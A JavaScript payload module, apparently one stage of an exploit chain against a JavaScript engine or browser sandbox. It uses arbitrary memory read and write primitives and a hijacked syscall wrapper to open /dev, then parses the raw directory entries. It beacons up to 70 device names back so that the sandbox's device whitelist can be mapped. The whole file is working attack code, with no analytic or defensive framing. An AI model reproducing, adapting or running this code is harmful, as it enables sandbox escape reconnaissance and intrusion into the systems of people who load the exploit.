// probe336 — parse /dev direntries with the confirmed layout:
//   d_fileno u32@0, d_reclen u16@4, d_type u8@6, d_namlen u8@7, d_name@8
// Beacon up to ~70 names so we can see the sandbox device whitelist.
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
let P = 0, buf = 0, basep = 0, fd = -1, got = -2;
function poc_prepare() {
  const s = '/dev'; P = malloc(16);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i));
  write8(P + s.length, 0);
  buf = malloc(0x4000); basep = malloc(8);
  for (let i = 0; i < 8; i++) write8(basep + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 0], tag: 'open_dev' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ rax: 196, address: t.syscall_wrapper, args: [fd, buf, 0x4000, basep], tag: 'getdents' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { if (v[1] !== null) fd = Number(BigInt.asIntN(64, v[1])); return false; }
  if (v[1] !== null) got = Number(BigInt.asIntN(64, v[1]));
  return true;
}
function poc_finish() {
  const names = [];
  try {
    let off = 0;
    while (off + 8 <= got) {
      const b = read_memory(buf + off, 8, 'd');
      const reclen = b[4] | (b[5] << 8);
      const type = b[6];
      const namlen = b[7];
      if (reclen < 8 || off + reclen > got) break;
      if (namlen > 0 && namlen < 128) {
        const nb = read_memory(buf + off + 8, namlen, 'n');
        let s = '';
        for (let i = 0; i < namlen; i++) s += String.fromCharCode(nb[i]);
        names.push(type === 4 ? s + '/' : s);
      }
      off += reclen;
    }
  } catch (x) { names.push('ERR'); }
  beacon('P336', `got=${got}|n=${names.length}|${names.slice(0, 70).join(' ')}`.slice(0, 900));
}
